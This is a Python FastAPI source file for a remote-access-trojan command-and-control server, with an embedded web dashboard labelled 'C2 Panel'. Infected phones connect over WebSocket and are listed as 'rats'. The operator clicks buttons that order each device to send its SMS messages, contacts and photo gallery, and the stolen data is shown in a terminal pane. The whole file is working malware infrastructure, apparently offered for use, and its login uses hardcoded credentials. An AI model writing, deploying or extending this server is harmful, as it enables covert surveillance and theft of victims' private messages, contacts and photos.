import json
import uvicorn
from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from fastapi.responses import HTMLResponse, JSONResponse
from pydantic import BaseModel

app = FastAPI()

# ⚠️ YOUR LOGIN
USERNAME = "admin"
PASSWORD = "SuperSecretPassword123"

active_rats = {}
active_panels = set()

HTML_PANEL = """
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>C2 Dashboard</title>
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <link href="https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600&family=JetBrains+Mono:wght@400;500&display=swap" rel="stylesheet">
    <style>
        *, *::before, *::after { box-sizing: border-box; margin: 0; padding: 0; }

        :root {
            --bg:        #07080d;
            --surface:   #0d0f18;
            --surface2:  #12141f;
            --border:    #1e2130;
            --border2:   #262a3d;
            --text:      #c8cdd8;
            --muted:     #5a6080;
            --accent:    #4f8ef7;
            --accent-dim:#1a2d52;
            --green:     #2ecc71;
            --green-dim: #0d2e1a;
            --red:       #e74c3c;
            --red-dim:   #2e0d0d;
            --mono:      'JetBrains Mono', monospace;
            --sans:      'Inter', sans-serif;
        }

        body {
            background: var(--bg);
            color: var(--text);
            font-family: var(--sans);
            font-size: 14px;
            line-height: 1.6;
            min-height: 100vh;
        }

        /* ── LOGIN ── */
        #login {
            display: flex;
            align-items: center;
            justify-content: center;
            min-height: 100vh;
            padding: 20px;
        }

        .login-box {
            width: 100%;
            max-width: 360px;
            background: var(--surface);
            border: 1px solid var(--border);
            border-radius: 12px;
            padding: 36px 32px;
        }

        .login-logo {
            display: flex;
            align-items: center;
            gap: 10px;
            margin-bottom: 28px;
        }

        .login-logo svg { flex-shrink: 0; }

        .login-logo-text {
            font-size: 16px;
            font-weight: 600;
            color: #fff;
            letter-spacing: 0.3px;
        }

        .login-logo-sub {
            font-size: 11px;
            color: var(--muted);
            font-family: var(--mono);
        }

        .field-label {
            font-size: 11px;
            font-weight: 500;
            color: var(--muted);
            text-transform: uppercase;
            letter-spacing: 0.8px;
            margin-bottom: 6px;
        }

        .field { margin-bottom: 16px; }

        input[type=text], input[type=password] {
            width: 100%;
            padding: 10px 14px;
            background: var(--bg);
            border: 1px solid var(--border2);
            border-radius: 7px;
            color: #fff;
            font-family: var(--mono);
            font-size: 13px;
            transition: border-color 0.15s;
        }

        input:focus {
            outline: none;
            border-color: var(--accent);
        }

        .btn-primary {
            width: 100%;
            padding: 11px;
            background: var(--accent);
            color: #fff;
            border: none;
            border-radius: 7px;
            font-family: var(--sans);
            font-size: 13px;
            font-weight: 600;
            cursor: pointer;
            margin-top: 8px;
            transition: opacity 0.15s;
        }

        .btn-primary:hover { opacity: 0.85; }

        .login-err {
            color: var(--red);
            font-size: 12px;
            margin-top: 10px;
            text-align: center;
            display: none;
        }

        /* ── DASHBOARD ── */
        #dashboard { display: none; height: 100vh; flex-direction: column; }

        /* topbar */
        .topbar {
            height: 52px;
            background: var(--surface);
            border-bottom: 1px solid var(--border);
            display: flex;
            align-items: center;
            padding: 0 20px;
            gap: 12px;
            flex-shrink: 0;
        }

        .topbar-logo {
            display: flex;
            align-items: center;
            gap: 8px;
            font-weight: 600;
            font-size: 14px;
            color: #fff;
        }

        .topbar-sep { flex: 1; }

        .status-pill {
            display: flex;
            align-items: center;
            gap: 6px;
            background: var(--surface2);
            border: 1px solid var(--border2);
            border-radius: 20px;
            padding: 4px 12px;
            font-size: 11px;
            font-family: var(--mono);
            color: var(--muted);
        }

        .status-dot {
            width: 7px; height: 7px;
            border-radius: 50%;
            background: var(--green);
            box-shadow: 0 0 6px var(--green);
            animation: pulse 2s infinite;
        }

        @keyframes pulse {
            0%, 100% { opacity: 1; }
            50%       { opacity: 0.4; }
        }

        /* main layout */
        .main {
            display: grid;
            grid-template-columns: 260px 1fr;
            flex: 1;
            overflow: hidden;
        }

        @media (max-width: 700px) {
            .main { grid-template-columns: 1fr; }
            .sidebar { border-right: none; border-bottom: 1px solid var(--border); max-height: 220px; }
        }

        /* sidebar */
        .sidebar {
            background: var(--surface);
            border-right: 1px solid var(--border);
            overflow-y: auto;
            padding: 16px;
        }

        .sidebar-title {
            font-size: 10px;
            font-weight: 600;
            color: var(--muted);
            text-transform: uppercase;
            letter-spacing: 1px;
            margin-bottom: 12px;
            padding-left: 4px;
        }

        .device-card {
            background: var(--surface2);
            border: 1px solid var(--border);
            border-radius: 9px;
            padding: 14px;
            margin-bottom: 10px;
            transition: border-color 0.15s;
        }

        .device-card:hover { border-color: var(--border2); }
        .device-card.selected { border-color: var(--accent); background: var(--accent-dim); }

        .device-row {
            display: flex;
            align-items: center;
            gap: 8px;
            margin-bottom: 12px;
        }

        .online-dot {
            width: 8px; height: 8px;
            border-radius: 50%;
            background: var(--green);
            box-shadow: 0 0 8px var(--green);
            flex-shrink: 0;
        }

        .offline-dot {
            width: 8px; height: 8px;
            border-radius: 50%;
            background: var(--red);
            flex-shrink: 0;
        }

        .device-id {
            font-family: var(--mono);
            font-size: 12px;
            font-weight: 500;
            color: #fff;
            flex: 1;
        }

        .device-badge {
            font-size: 10px;
            padding: 2px 7px;
            border-radius: 10px;
            font-family: var(--mono);
        }

        .badge-online { background: var(--green-dim); color: var(--green); }
        .badge-offline { background: var(--red-dim); color: var(--red); }

        .cmd-grid {
            display: grid;
            grid-template-columns: 1fr 1fr 1fr;
            gap: 6px;
        }

        .cmd-btn {
            background: var(--surface);
            border: 1px solid var(--border2);
            color: var(--text);
            border-radius: 6px;
            padding: 7px 4px;
            font-size: 11px;
            font-family: var(--sans);
            cursor: pointer;
            text-align: center;
            transition: background 0.15s, border-color 0.15s, color 0.15s;
            line-height: 1.3;
        }

        .cmd-btn:hover {
            background: var(--accent-dim);
            border-color: var(--accent);
            color: var(--accent);
        }

        .cmd-icon { display: block; font-size: 15px; margin-bottom: 2px; }

        .no-devices {
            text-align: center;
            color: var(--muted);
            font-size: 12px;
            padding: 32px 0;
            font-family: var(--mono);
        }

        /* output panel */
        .output-panel {
            display: flex;
            flex-direction: column;
            overflow: hidden;
            padding: 20px;
            gap: 12px;
        }

        .output-topbar {
            display: flex;
            align-items: center;
            justify-content: space-between;
            flex-shrink: 0;
        }

        .output-title {
            font-size: 12px;
            font-weight: 600;
            color: var(--muted);
            text-transform: uppercase;
            letter-spacing: 0.8px;
        }

        .output-actions { display: flex; gap: 8px; }

        .btn-ghost {
            background: transparent;
            border: 1px solid var(--border2);
            color: var(--muted);
            border-radius: 6px;
            padding: 5px 12px;
            font-size: 11px;
            font-family: var(--sans);
            cursor: pointer;
            transition: color 0.15s, border-color 0.15s;
        }

        .btn-ghost:hover { color: var(--red); border-color: var(--red); }

        .terminal {
            flex: 1;
            background: #000;
            border: 1px solid var(--border);
            border-radius: 10px;
            padding: 18px 20px;
            font-family: var(--mono);
            font-size: 13px;
            color: #a8c0a0;
            white-space: pre-wrap;
            overflow-y: auto;
            line-height: 1.65;
        }

        .terminal .prompt {
            color: var(--accent);
            user-select: none;
        }

        .terminal .waiting {
            color: var(--muted);
            font-style: italic;
        }

        #image-display {
            max-width: 100%;
            border-radius: 8px;
            border: 1px solid var(--border);
            display: none;
            margin-top: 4px;
        }

        /* scrollbar */
        ::-webkit-scrollbar { width: 5px; }
        ::-webkit-scrollbar-track { background: transparent; }
        ::-webkit-scrollbar-thumb { background: var(--border2); border-radius: 10px; }
    </style>
</head>
<body>

<!-- LOGIN -->
<div id="login">
    <div class="login-box">
        <div class="login-logo">
            <svg width="32" height="32" viewBox="0 0 32 32" fill="none">
                <rect width="32" height="32" rx="8" fill="#1a2d52"/>
                <path d="M8 16L14 10L20 16L14 22L8 16Z" fill="#4f8ef7" opacity="0.6"/>
                <path d="M14 10L20 16L26 10L20 4L14 10Z" fill="#4f8ef7"/>
                <path d="M14 22L20 16L26 22L20 28L14 22Z" fill="#4f8ef7" opacity="0.4"/>
            </svg>
            <div>
                <div class="login-logo-text">C2 Panel</div>
                <div class="login-logo-sub">Secure Access</div>
            </div>
        </div>

        <div class="field">
            <div class="field-label">Username</div>
            <input type="text" id="user" placeholder="Enter username" autocomplete="off">
        </div>
        <div class="field">
            <div class="field-label">Password</div>
            <input type="password" id="pass" placeholder="Enter password">
        </div>
        <button class="btn-primary" onclick="doLogin()">Connect</button>
        <div class="login-err" id="login-err">Invalid credentials</div>
    </div>
</div>

<!-- DASHBOARD -->
<div id="dashboard">
    <div class="topbar">
        <div class="topbar-logo">
            <svg width="22" height="22" viewBox="0 0 32 32" fill="none">
                <rect width="32" height="32" rx="8" fill="#1a2d52"/>
                <path d="M8 16L14 10L20 16L14 22L8 16Z" fill="#4f8ef7" opacity="0.6"/>
                <path d="M14 10L20 16L26 10L20 4L14 10Z" fill="#4f8ef7"/>
                <path d="M14 22L20 16L26 22L20 28L14 22Z" fill="#4f8ef7" opacity="0.4"/>
            </svg>
            C2 Dashboard
        </div>
        <div class="topbar-sep"></div>
        <div class="status-pill">
            <span class="status-dot"></span>
            <span id="node-count">0 nodes</span>
        </div>
    </div>

    <div class="main">
        <div class="sidebar">
            <div class="sidebar-title">Connected Devices</div>
            <div id="devices"><div class="no-devices">No devices online</div></div>
        </div>

        <div class="output-panel">
            <div class="output-topbar">
                <span class="output-title">Terminal Output</span>
                <div class="output-actions">
                    <button class="btn-ghost" onclick="clearOutput()">Clear</button>
                </div>
            </div>
            <div class="terminal" id="output-box"><span class="waiting">Waiting for data...</span></div>
            <img id="image-display" src="" alt="Received image">
        </div>
    </div>
</div>

<script>
    let ws;

    function doLogin() {
        let u = document.getElementById('user').value;
        let p = document.getElementById('pass').value;
        fetch('/api/login', {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({username: u, password: p})
        }).then(res => {
            if (res.ok) {
                document.getElementById('login').style.display = 'none';
                let d = document.getElementById('dashboard');
                d.style.display = 'flex';
                connectWS();
            } else {
                document.getElementById('login-err').style.display = 'block';
            }
        });
    }

    document.getElementById('pass').addEventListener('keydown', e => {
        if (e.key === 'Enter') doLogin();
    });

    function connectWS() {
        let proto = location.protocol === 'https:' ? 'wss://' : 'ws://';
        ws = new WebSocket(proto + location.host + '/ws/panel');
        ws.onmessage = function(e) {
            let msg = JSON.parse(e.data);
            if (msg.type === 'device_list') {
                renderDevices(msg.devices);
            } else if (msg.type === 'output') {
                setOutput(msg.data);
                document.getElementById('image-display').style.display = 'none';
            } else if (msg.type === 'gallery') {
                setOutput('[+] Image received');
                let img = document.getElementById('image-display');
                img.src = 'data:image/jpeg;base64,' + msg.image;
                img.style.display = 'block';
            }
        };
        ws.onclose = () => setTimeout(connectWS, 3000);
    }

    function setOutput(text) {
        let box = document.getElementById('output-box');
        box.innerHTML = '';
        box.appendChild(document.createTextNode(text));
    }

    function renderDevices(devices) {
        let container = document.getElementById('devices');
        let count = document.getElementById('node-count');
        count.textContent = devices.length + (devices.length === 1 ? ' node' : ' nodes');

        if (devices.length === 0) {
            container.innerHTML = '<div class="no-devices">No devices online</div>';
            return;
        }

        container.innerHTML = '';
        devices.forEach(dev => {
            let div = document.createElement('div');
            div.className = 'device-card';
            div.innerHTML = `
                <div class="device-row">
                    <span class="${dev.online ? 'online-dot' : 'offline-dot'}"></span>
                    <span class="device-id">${dev.id}</span>
                    <span class="device-badge ${dev.online ? 'badge-online' : 'badge-offline'}">${dev.online ? 'online' : 'offline'}</span>
                </div>
                <div class="cmd-grid">
                    <button class="cmd-btn" onclick="sendCmd('${dev.id}','get_sms')">
                        <span class="cmd-icon">💬</span>SMS
                    </button>
                    <button class="cmd-btn" onclick="sendCmd('${dev.id}','get_contacts')">
                        <span class="cmd-icon">👤</span>Contacts
                    </button>
                    <button class="cmd-btn" onclick="sendCmd('${dev.id}','get_gallery')">
                        <span class="cmd-icon">🖼</span>Gallery
                    </button>
                </div>
            `;
            container.appendChild(div);
        });
    }

    function sendCmd(deviceId, action) {
        setOutput('[*] Sending ' + action + ' → ' + deviceId + '...');
        document.getElementById('image-display').style.display = 'none';
        if (ws && ws.readyState === WebSocket.OPEN) {
            ws.send(JSON.stringify({type: 'command', target: deviceId, action: action}));
        }
    }

    function clearOutput() {
        let box = document.getElementById('output-box');
        box.innerHTML = '<span class="waiting">Waiting for data...</span>';
        document.getElementById('image-display').style.display = 'none';
    }
</script>
</body>
</html>
"""

class LoginReq(BaseModel):
    username: str
    password: str

@app.post("/api/login")
async def login(req: LoginReq):
    if req.username == USERNAME and req.password == PASSWORD:
        return JSONResponse(content={"status": "ok"})
    return JSONResponse(status_code=401, content={"error": "Invalid credentials"})

@app.get("/")
async def get_panel():
    return HTMLResponse(HTML_PANEL)

@app.websocket("/ws/{client_type}")
async def handle_ws(websocket: WebSocket, client_type: str):
    await websocket.accept()

    if client_type == "panel":
        active_panels.add(websocket)
        await send_device_list(websocket)
        try:
            while True:
                data = json.loads(await websocket.receive_text())
                if data.get("type") == "command":
                    target = data.get("target")
                    if target in active_rats:
                        await active_rats[target].send_text(json.dumps({"action": data.get("action")}))
        except WebSocketDisconnect:
            active_panels.discard(websocket)
    else:
        device_id = client_type
        active_rats[device_id] = websocket
        await broadcast_device_list()
        try:
            while True:
                msg = await websocket.receive_text()
                for panel in active_panels:
                    await panel.send_text(msg)
        except WebSocketDisconnect:
            active_rats.pop(device_id, None)
            await broadcast_device_list()

async def send_device_list(panel_ws: WebSocket):
    devices = [{"id": dev_id, "online": True} for dev_id in active_rats.keys()]
    await panel_ws.send_text(json.dumps({"type": "device_list", "devices": devices}))

async def broadcast_device_list():
    for panel in list(active_panels):
        await send_device_list(panel)

if __name__ == "__main__":
    uvicorn.run(app, host="0.0.0.0", port=10000)
